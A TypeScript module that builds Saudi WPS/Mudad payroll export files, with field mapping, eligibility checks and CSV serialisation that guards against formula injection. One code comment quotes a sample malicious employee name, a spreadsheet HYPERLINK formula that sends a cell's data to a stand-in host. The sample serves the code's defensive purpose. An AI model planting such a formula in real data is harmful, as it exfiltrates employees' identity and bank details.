/**
 * Saudi WPS / Mudad wage-file builders (pure, framework-free — unit tested).
 *
 * Two channels with DIFFERENT eligibility:
 * - **Mudad**: documents salaries paid by ANY method, so it includes bank AND
 *   cash employees (cash employees carry an empty IBAN + a "cash" payment flag).
 * - **Bank file (SARIE)**: a direct bank transfer, so it needs a valid Saudi
 *   IBAN and bank payment — cash/no-IBAN employees are excluded from it.
 *
 * IMPORTANT: the exact column layout differs by bank and by Mudad version;
 * verify against your bank's/Mudad's own template before submitting. The file
 * keys on the numeric bank code, derived reliably from each IBAN.
 *
 * OFFICIAL WPS/Mudad field mapping (MHRSD Wage Protection semantics):
 *   BAS-MOL  <- qiwa_basic_salary            (contractual basic wage)
 *   HALI-MOL <- qiwa_housing_allowance       (contractual housing allowance)
 *   OEA-MOL  <- qiwa_transport_allowance + qiwa_other_cash_allowances
 *               + current-period other entitlements (additions/incentives/bonuses,
 *                 carried in `otherAllowances` from the payroll computation)
 *   ALL-MOL  <- BAS-MOL + HALI-MOL + OEA-MOL  (derived, decimal-safe)
 *   AMT-B32  <- actual amount paid/transferred (netSalary) — NEVER a Qiwa value.
 *
 * The Qiwa contractual components are the authoritative source for the registered
 * contractual wage. They are NOT payroll values and do not alter payroll. Missing
 * (NULL) contractual components FAIL export closed for the affected employee.
 */
import { deriveSaudiBankCode, isValidSaudiIban, normalizeIban } from '@shared/lib/saudiBank';
import {
  hasAllQiwaComponents,
  missingQiwaComponentKeys,
  round2 as round2Decimal,
  type QiwaComponents,
} from '@modules/salaries/lib/qiwaContract';

export interface WpsEmployeeInput {
  employeeId: string;
  name: string;
  nationalId: string;
  iban: string;
  paymentMethod: 'bank' | 'cash';
  basicSalary: number;
  otherAllowances: number;
  deductions: number;
  netSalary: number;
  /** Authoritative Qiwa contractual components (NULL = unknown → blocks export). */
  qiwa: QiwaComponents;
}

export interface WpsEstablishment {
  companyName: string;
  molEstablishmentNumber: string;
  employerIban: string;
  employerBankCode: string | null;
}

export interface WpsRow {
  name: string;
  nationalId: string;
  iban: string;
  bankCode: string;
  paymentMethod: 'bank' | 'cash';
  /** True when the row can go into the bank (SARIE) file: bank payment + valid IBAN. */
  bankEligible: boolean;
  basicSalary: number;
  housingAllowance: number;
  otherAllowances: number;
  deductions: number;
  netSalary: number;
  /** Official WPS record fields (derived from Qiwa contractual components). */
  basMol: number;
  haliMol: number;
  oeaMol: number;
  allMol: number;
  amtB32: number;
}

export interface WpsNotice {
  name: string;
  reason: string;
}

export interface WpsBlockedNotice extends WpsNotice {
  /** Which Qiwa contractual components are missing (unknown/NULL). */
  missing: string[];
}

export interface WpsBuildResult {
  /** All identifiable employees — the Mudad set (bank + cash). */
  rows: WpsRow[];
  /** Employees kept out of the BANK file (cash or invalid IBAN), with reason. */
  bankExcluded: WpsNotice[];
  /** Employees whose net is below the legal minimum ratio (Mudad may reject). */
  warnings: WpsNotice[];
  /** Employees dropped entirely (no national id — can't be filed anywhere). */
  dropped: WpsNotice[];
  /**
   * Employees blocked from BOTH files: required Qiwa contractual components are
   * missing (NULL/unknown). Export must fail closed while any of these remain.
   */
  blocked: WpsBlockedNotice[];
}

/** True when the build can safely produce a file (no employee blocked). */
export const canExportWps = (result: WpsBuildResult): boolean => result.blocked.length === 0;

/** Minimum net-to-gross ratio the labor system requires (Mudad rejects below this). */
export const WPS_MIN_NET_RATIO = 0.5;

const round2 = round2Decimal;

function toWpsRow(emp: WpsEmployeeInput): WpsRow {
  const iban = normalizeIban(emp.iban);
  const validIban = isValidSaudiIban(iban);

  // Official WPS mapping — only reached once all Qiwa components are present.
  const basMol = round2(emp.qiwa.basic ?? 0);
  const haliMol = round2(emp.qiwa.housing ?? 0);
  // OEA-MOL = contractual transport + other cash allowances + current-period
  // other entitlements (additions/incentives/bonuses already in otherAllowances).
  const oeaMol = round2((emp.qiwa.transport ?? 0) + (emp.qiwa.otherCash ?? 0) + (emp.otherAllowances || 0));
  const allMol = round2(basMol + haliMol + oeaMol);
  const amtB32 = round2(emp.netSalary); // actual amount paid/transferred — never a Qiwa value.

  return {
    name: emp.name,
    nationalId: emp.nationalId,
    iban: validIban ? iban : '',
    bankCode: validIban ? (deriveSaudiBankCode(iban) ?? '') : '',
    paymentMethod: emp.paymentMethod,
    bankEligible: emp.paymentMethod === 'bank' && validIban,
    // Legacy display columns (kept for backward compatibility of existing views/tests).
    basicSalary: basMol,
    housingAllowance: haliMol,
    otherAllowances: oeaMol,
    deductions: round2(emp.deductions),
    netSalary: amtB32,
    // Official WPS fields.
    basMol,
    haliMol,
    oeaMol,
    allMol,
    amtB32,
  };
}

export function buildWpsExport(inputs: WpsEmployeeInput[]): WpsBuildResult {
  const rows: WpsRow[] = [];
  const bankExcluded: WpsNotice[] = [];
  const warnings: WpsNotice[] = [];
  const dropped: WpsNotice[] = [];
  const blocked: WpsBlockedNotice[] = [];

  for (const emp of inputs) {
    if (!emp.nationalId?.trim()) {
      dropped.push({ name: emp.name, reason: 'missing_national_id' });
      continue;
    }

    // Fail closed: required Qiwa contractual components must be present (NULL is
    // unknown, never substituted with base salary / internal allowances / zero).
    if (!hasAllQiwaComponents(emp.qiwa)) {
      blocked.push({
        name: emp.name,
        reason: 'qiwa_components_incomplete',
        missing: missingQiwaComponentKeys(emp.qiwa),
      });
      continue;
    }

    const row = toWpsRow(emp);
    rows.push(row);

    if (!row.bankEligible) {
      bankExcluded.push({
        name: emp.name,
        reason: emp.paymentMethod !== 'bank' ? 'payment_method_cash' : 'invalid_iban',
      });
    }

    if (row.allMol > 0 && row.netSalary < WPS_MIN_NET_RATIO * row.allMol) {
      warnings.push({ name: emp.name, reason: 'net_below_half_gross' });
    }
  }

  return { rows, bankExcluded, warnings, dropped, blocked };
}

/** The Mudad set: every identifiable employee (bank + cash). */
export const mudadRows = (result: WpsBuildResult): WpsRow[] => result.rows;

/** The bank-file set: only bank-paid employees with a valid IBAN. */
export const bankRows = (result: WpsBuildResult): WpsRow[] => result.rows.filter((r) => r.bankEligible);

const PAYMENT_LABEL: Record<'bank' | 'cash', string> = { bank: 'بنك', cash: 'نقدي' };

// Shared money/identity columns, using the official WPS/Mudad field semantics.
const BASE_COLUMNS: ReadonlyArray<{ key: keyof WpsRow; label: string }> = [
  { key: 'nationalId', label: 'رقم الهوية/الإقامة' },
  { key: 'name', label: 'اسم الموظف' },
  { key: 'iban', label: 'الآيبان' },
  { key: 'bankCode', label: 'كود البنك' },
  { key: 'basMol', label: 'الأجر الأساسي (BAS-MOL)' },
  { key: 'haliMol', label: 'بدل السكن (HALI-MOL)' },
  { key: 'oeaMol', label: 'بدلات أخرى (OEA-MOL)' },
  { key: 'allMol', label: 'إجمالي المستحقات (ALL-MOL)' },
  { key: 'deductions', label: 'الاستقطاعات' },
  { key: 'amtB32', label: 'المبلغ المحوّل فعلياً (AMT-B32)' },
];

// Kept exported for tests/backward reference.
export const WPS_COLUMNS = BASE_COLUMNS;

/**
 * A cell whose text starts with one of these is evaluated as a FORMULA by Excel,
 * LibreOffice and Google Sheets when the CSV is opened (CWE-1236).
 * Numbers never start with one, so money and IBAN columns are unaffected.
 */
const FORMULA_TRIGGER = /^[=+\-@\t\r]/u;

/**
 * Serialises one CSV cell.
 *
 * Two separate concerns, both required:
 *  1. Structural escaping — quotes, commas, newlines — so a value cannot inject
 *     extra columns or rows.
 *  2. Formula neutralisation — a leading = + - @ TAB or CR is prefixed with a
 *     single quote, the standard neutraliser that spreadsheets strip on render.
 *
 * (2) matters here specifically: this file builds the WPS/Mudad wage file, which
 * carries employee names, national IDs, IBANs and net salaries, and which finance
 * staff open in Excel before uploading it to the bank/government portal. An
 * employee name such as `=HYPERLINK("http://x?d="&C2,"y")` would otherwise
 * evaluate on their machine. Names are user-supplied and can also arrive through
 * the Arabic employee Excel import, so they are not trustworthy input.
 */
const csvCell = (value: string | number): string => {
  let s = String(value ?? '');
  if (FORMULA_TRIGGER.test(s)) s = `'${s}`;
  return /[",\r\n]/u.test(s) ? `"${s.replaceAll('"', '""')}"` : s;
};

/** Mudad-style CSV: includes a payment-method column (bank/cash) + the month. */
export function toMudadCsv(rows: WpsRow[], monthYear: string): string {
  const header = [...BASE_COLUMNS.map((c) => c.label), 'طريقة الدفع', 'الشهر'];
  const lines = [header.map(csvCell).join(',')];
  for (const row of rows) {
    const cells = BASE_COLUMNS.map((c) => row[c.key] as string | number);
    lines.push([...cells, PAYMENT_LABEL[row.paymentMethod], monthYear].map(csvCell).join(','));
  }
  return lines.join('\r\n');
}

/**
 * Bank-file worksheet as an array-of-arrays (fed to SheetJS by the caller):
 * establishment header block, then the employee table (bank-eligible rows only).
 */
export function toBankWpsAoa(
  rows: WpsRow[],
  establishment: WpsEstablishment,
  monthYear: string,
): (string | number)[][] {
  return [
    ['ملف حماية الأجور (WPS)'],
    ['المنشأة', establishment.companyName],
    ['رقم المنشأة (مكتب العمل)', establishment.molEstablishmentNumber],
    ['آيبان المنشأة', establishment.employerIban],
    ['كود بنك المنشأة', establishment.employerBankCode ?? ''],
    ['الشهر', monthYear],
    [],
    BASE_COLUMNS.map((c) => c.label),
    ...rows.map((row) => BASE_COLUMNS.map((c) => row[c.key] as string | number)),
  ];
}
